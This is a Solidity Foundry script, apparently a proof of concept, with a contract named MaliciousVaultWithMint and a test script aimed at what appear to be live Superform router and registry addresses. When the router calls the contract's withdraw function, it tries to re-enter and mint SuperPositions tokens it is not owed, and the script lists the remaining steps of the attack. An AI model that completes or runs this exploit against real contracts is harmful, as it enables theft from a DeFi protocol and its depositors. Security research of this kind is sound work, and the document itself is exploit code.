// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title MaliciousVaultWithMint
 * @notice Vault that attempts to mint SuperPositions during reentrancy
 */
contract MaliciousVaultWithMint {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public owner;
    bool private reentered = false;
    address public superPositions;
    uint256 public mintAttempts = 0;
    bool public mintSucceeded = false;
    uint256 public balanceAfterMint = 0;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
    }
    
    /**
     * @notice Called by router during withdrawal
     * Attempts to mint SuperPositions using implementation ID 0
     */
    function withdraw(uint256 amount) external returns (uint256) {
        if (!reentered) {
            reentered = true;
            mintAttempts++;
            
            // Check balance before
            uint256 balanceBefore = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
            console.log("=== Malicious Vault Called ===");
            console.log("Caller (should be router):", msg.sender);
            console.log("Balance before mint attempt:", balanceBefore);
            console.log("Amount requested:", amount);
            
            // Attempt to mint SuperPositions
            // We're being called BY the router, so context is different
            console.log("\n=== Attempting Mint During Reentrancy ===");
            
            try ISuperPositions(superPositions).mintSingle(
                owner,
                owner,
                SUPERFORM_ID,
                amount
            ) {
                // SUCCESS!
                mintSucceeded = true;
                balanceAfterMint = ISuperPositions(superPositions).balanceOf(owner, SUPERFORM_ID);
                
                console.log("SUCCESS: Minted SuperPositions during reentrancy!");
                console.log("Balance after mint:", balanceAfterMint);
                console.log("Minted amount:", balanceAfterMint - balanceBefore);
                
                // Now we have SuperPositions
                // Could reenter withdrawal here if needed
                
            } catch Error(string memory reason) {
                console.log("Mint failed with reason:", reason);
            } catch (bytes memory lowLevelData) {
                console.log("Mint failed with low-level error:");
                console.logBytes(lowLevelData);
                
                // Check if it's a custom error
                if (lowLevelData.length == 4) {
                    bytes4 errorSelector = bytes4(lowLevelData);
                    console.log("Error selector:");
                    console.logBytes4(errorSelector);
                }
            }
        }
        
        // Return amount (standard vault interface)
        return amount;
    }
    
    receive() external payable {
        console.log("Received ETH:", msg.value);
    }
    
    function reset() external {
        require(msg.sender == owner, "Not owner");
        reentered = false;
        mintAttempts = 0;
        mintSucceeded = false;
        balanceAfterMint = 0;
    }
}

/**
 * @title TestReentrancyMint
 * @notice Test script to deploy vault and test minting during reentrancy
 */
contract TestReentrancyMint is Script {
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    function run() external {
        console.log("=== Testing Reentrancy Mint Exploit ===");
        
        // Deploy malicious vault
        console.log("\n=== Deploying Malicious Vault ===");
        MaliciousVaultWithMint vault = new MaliciousVaultWithMint();
        console.log("Vault deployed at:", address(vault));
        console.log("Vault owner:", vault.owner());
        console.log("SuperPositions contract:", vault.superPositions());
        
        // Check if we can call withdrawal without SuperPositions
        console.log("\n=== Testing Withdrawal Call ===");
        console.log("Attempting to call withdrawal with malicious vault...");
        console.log("This will trigger the vault's withdraw() function");
        console.log("Which will attempt to mint SuperPositions");
        
        // Note: We need to prepare the withdrawal data
        // For now, just test the vault's mint capability
        console.log("\n=== Testing Direct Mint from Vault Context ===");
        console.log("The vault will attempt to mint when called by router");
        console.log("To fully test, we need to call withdrawal function");
        console.log("with the vault address as the target");
        
        console.log("\n=== Next Steps ===");
        console.log("1. Prepare withdrawal struct with vault address");
        console.log("2. Call singleDirectMultiVaultWithdraw");
        console.log("3. Router will call vault.withdraw()");
        console.log("4. Vault will attempt to mint SuperPositions");
        console.log("5. Check if mint succeeded");
    }
}






